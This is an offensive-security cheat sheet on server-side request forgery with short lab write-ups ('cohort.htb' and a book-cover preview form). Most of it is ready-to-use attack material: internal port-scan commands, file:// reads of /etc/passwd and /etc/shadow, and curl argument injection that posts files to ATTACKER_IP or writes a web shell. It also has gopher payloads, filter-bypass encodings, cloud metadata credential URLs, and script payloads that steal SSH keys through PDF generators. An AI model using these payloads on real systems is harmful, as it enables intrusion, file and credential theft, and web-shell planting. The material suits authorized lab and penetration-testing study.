# Server-Side Request Forgery (SSRF)

Manipulate a web application into making requests to arbitrary URLs from the server.

---

## URL Schemes

| Scheme | Use Case |
|--------|----------|
| `http://` / `https://` | Access internal endpoints, bypass WAFs |
| `file://` | Read local files (LFI) |
| `gopher://` | Send arbitrary bytes (POST requests, DB queries) |

---

## Confirm SSRF

```bash
# Start listener
nc -lnvp 8000

# Inject your URL in vulnerable parameter
http://YOUR_IP:8000/ssrf
```

If you receive a connection, SSRF is confirmed.

---

## Internal Port Scan

### Generate Ports Wordlist

```bash
seq 1 10000 > ports.txt
```

### Fuzz Open Ports

```bash
ffuf -w ./ports.txt:FUZZ \
     -u http://TARGET/index.php \
     -X POST \
     -H "Content-Type: application/x-www-form-urlencoded" \
     -d "url=http://127.0.0.1:FUZZ/&param=value" \
     -fr "Failed to connect"
```

---

## Enumerate Internal Endpoints

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt:FUZZ \
     -u http://TARGET/index.php \
     -X POST \
     -H "Content-Type: application/x-www-form-urlencoded" \
     -d "url=http://internal.host/FUZZ.php&param=value" \
     -fr "404 Not Found"
```

---

## Local File Inclusion via SSRF

```
file:///etc/passwd
file:///proc/self/environ
file:///var/www/html/config.php
```

---

## Curl Argument Injection (Multiple URL Abuse)

When the backend uses curl and passes user input directly, curl's multiple URL feature can be abused.

### LFI via Multiple URLs

Curl processes multiple space-separated URLs. If input isn't properly sanitized:

```bash
# Backend code: curl -s $user_input
# Payload - add a second URL with file:// protocol
http://127.0.0.1 file:///etc/passwd
```

**Example exploitation:**

```http
POST /index.php HTTP/1.1
Host: target.htb
Content-Type: application/x-www-form-urlencoded

url=http://127.0.0.1 file:///etc/passwd
```

This works because curl treats `http://127.0.0.1` and `file:///etc/passwd` as two separate requests.

### File Exfiltration via --data @

Abuse curl's `--data @filename` option to POST file contents to attacker:

```bash
# Payload
http://ATTACKER_IP --data @/etc/passwd

# Start listener
nc -nlvp 80
```

**Example:**

```http
POST /index.php HTTP/1.1
Host: target.htb
Content-Type: application/x-www-form-urlencoded

url=http://10.10.14.145 --data @/etc/passwd
```

The target server will POST the contents of `/etc/passwd` to your listener.

### Other Useful Curl Arguments

```bash
# Write output to file (webshell upload)
http://ATTACKER_IP/shell.php -o /var/www/html/shell.php

# Read file to stdout
file:///etc/shadow

# Combine techniques
http://127.0.0.1 --data @/var/www/html/index.php
```

### Detection

Look for User-Agent in requests:
```
User-Agent: curl/7.81.0
```

This indicates curl is making backend requests and may be vulnerable to argument injection.

---

## Gopher Protocol (Send POST Requests)

Use gopher to send arbitrary HTTP requests (e.g., POST with body).

### Manual Gopher URL

```
gopher://TARGET:80/_POST%20/admin.php%20HTTP/1.1%0D%0AHost:%20TARGET%0D%0AContent-Length:%2013%0D%0AContent-Type:%20application/x-www-form-urlencoded%0D%0A%0D%0Aadminpw=admin
```

**Note:** URL-encode the gopher URL twice when injecting into a POST parameter.

### Gopherus (Generate Gopher URLs)

```bash
# Requires Python 2.7
git clone https://github.com/tarunkant/Gopherus
cd Gopherus

# Supported services: MySQL, PostgreSQL, FastCGI, Redis, SMTP, Zabbix, memcache
python2.7 gopherus.py --exploit mysql
python2.7 gopherus.py --exploit smtp
python2.7 gopherus.py --exploit redis
```

---

## Blind SSRF

No response reflected, but can still:
- Port scan (different error messages for open/closed)
- Enumerate files (different errors for existing/non-existing)
- Send payloads to internal services blindly

### Detect Open Ports (Blind)

Look for different error messages:
- Closed port: `Something went wrong!`
- Open port: `Date unavailable` (or different error)

```bash
ffuf -w ./ports.txt:FUZZ \
     -u http://TARGET/index.php \
     -X POST \
     -H "Content-Type: application/x-www-form-urlencoded" \
     -d "url=http://127.0.0.1:FUZZ/" \
     -mr "Date unavailable"
```

---

## Source Validator to Internal Status Page (Cohort)

The public `https://cohort.htb/portal.html` sent a JSON `POST /api/validate` request with a source URL and format. A listener at `10.10.14.213:80` received a request from the server with `User-Agent: CohortInsights/1.0 (+source-validator)`, confirming that the server fetched the supplied URL.

```http
POST /api/validate HTTP/1.1
Host: cohort.htb
Content-Type: application/json

{"url":"http://10.10.14.213","format":"csv"}
```

The validator rejected `http://127.0.0.1:80` as an internal or loopback address, but `http://0` returned the site's HTML. Using that accepted host, `http://0:8888` previewed a marimo login page and `http://0:5000` returned a JSON 405 response. A request to the local-only nginx status endpoint then exposed its upstream map:

```http
POST /api/validate HTTP/1.1
Host: cohort.htb
Content-Type: application/json

{"url":"http://0/status","format":"parquet"}
```

The successful response had `fetched_status: 200` and a `preview` containing `cohort-edge` upstreams. It identified the `insights-api` at `127.0.0.1:5000` and the notebooks host `nb-1be3782a8afd3ad5.cohort.htb` at `127.0.0.1:8888`. The notebook hostname was then reached directly over HTTPS; see [marimo](../things-i-have-pwnd-before/marimo.md).

## SSRF Bypass Techniques

### Localhost Alternatives

```
http://127.0.0.1
http://localhost
http://127.1
http://127.0.1
http://0.0.0.0
http://0
http://[::1]
http://[0000::1]
http://localtest.me
http://127.0.0.1.nip.io
```

### URL Encoding

```
http://127.0.0.1  →  http://%31%32%37%2e%30%2e%30%2e%31
```

### Double URL Encoding

```
http://127.0.0.1  →  http://%2531%2532%2537%252e%2530%252e%2530%252e%2531
```

### Decimal IP

```
http://127.0.0.1  →  http://2130706433
```

### Hex IP

```
http://127.0.0.1  →  http://0x7f000001
```

### DNS Rebinding

Point a domain to internal IP after initial DNS check passes.

---

## Cloud Metadata Endpoints

### AWS

```
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/user-data
```

### GCP

```
http://169.254.169.254/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/
```
(Requires header: `Metadata-Flavor: Google`)

### Azure

```
http://169.254.169.254/metadata/instance?api-version=2021-02-01
```
(Requires header: `Metadata: true`)

---

## SSRF via HTML Injection in Dynamically Generated PDFs

When a web application generates PDFs from user input (e.g., tracking numbers, invoices, reports), injecting HTML/JavaScript can achieve SSRF and local file read.

### Confirm JavaScript Execution

Input into the field that gets rendered in the PDF:

```html
<script>document.write('TESTING THIS')</script>
```

If the text appears in the generated PDF, JavaScript is executing during PDF generation.

### Local File Read via XHR

Use `XMLHttpRequest` to read local files from the server generating the PDF:

```html
<script>
x=new XMLHttpRequest;
x.onload=function(){
document.write(this.responseText)};
x.open("GET","file:///etc/passwd");
x.send();
</script>
```

Paste this into the input field, trigger PDF generation, and the file contents render in the PDF.

### Other Useful File Targets

```html
<!-- SSH keys -->
<script>x=new XMLHttpRequest;x.onload=function(){document.write('<pre>'+this.responseText+'</pre>')};x.open("GET","file:///root/.ssh/id_rsa");x.send();</script>

<!-- Web app config -->
<script>x=new XMLHttpRequest;x.onload=function(){document.write('<pre>'+this.responseText+'</pre>')};x.open("GET","file:///var/www/html/config.php");x.send();</script>

<!-- /etc/shadow (if running as root) -->
<script>x=new XMLHttpRequest;x.onload=function(){document.write('<pre>'+this.responseText+'</pre>')};x.open("GET","file:///etc/shadow");x.send();</script>
```

### References

- [SSRF via HTML Injection in PDF on AWS EC2](https://blog.appsecco.com/finding-ssrf-via-html-injection-inside-a-pdf-file-on-aws-ec2-214cc5ec5d90)
- [Local File Read via XSS in Dynamically Generated PDFs](https://web.archive.org/web/20221207162417/https://blog.noob.ninja/local-file-read-via-xss-in-dynamically-generated-pdf/)

---

## Common SSRF Parameters

```
url=
uri=
path=
dest=
redirect=
next=
data=
reference=
site=
html=
val=
validate=
domain=
callback=
return=
page=
feed=
host=
port=
to=
out=
view=
dir=
```

---

## Cover-preview SSRF with a returned file path

The observed book submission form accepted a URL for a cover image. Entering the URL alone did not fetch it; pressing **Preview** sent `POST /upload-cover`. A listener then received a `GET` from the server, confirming the server-side fetch.

```bash
nc -nlvp 80
# GET /testbook.txt HTTP/1.1
# User-Agent: python-requests/2.25.1
```

The preview response returned a path. A default image path was the baseline when the fetch did not return useful content. Save the multipart preview request from Burp to `request.txt`, replace the port in its `bookurl` field with `FUZZ`, and compare response sizes with `ffuf`:

```http
POST /upload-cover HTTP/1.1
Host: TARGET
Content-Type: multipart/form-data; boundary=BOUNDARY

--BOUNDARY
Content-Disposition: form-data; name="bookurl"

http://127.0.0.1:FUZZ/
--BOUNDARY
Content-Disposition: form-data; name="bookfile"; filename=""
Content-Type: application/octet-stream

--BOUNDARY--
```

```bash
seq 80 10000 > ports.txt
ffuf -request-proto http -request request.txt -w ports.txt:FUZZ -v -ac
```

The observed outlier was port `5000`. Requesting that port through `bookurl` exposed the internal API's JSON index. The index listed metadata routes; the authors welcome-message route exposed a credential that authenticated over SSH.

```text
[Status: 200, Size: 51]
FUZZ: 5000
"endpoint":"/api/latest/metadata/messages/authors"
"template_mail_message":"... Username: USER ... Password: PASSWORD ..."
```

Submit `http://127.0.0.1:5000/api/latest/metadata/messages/authors` as the next `bookurl` and inspect the returned content.
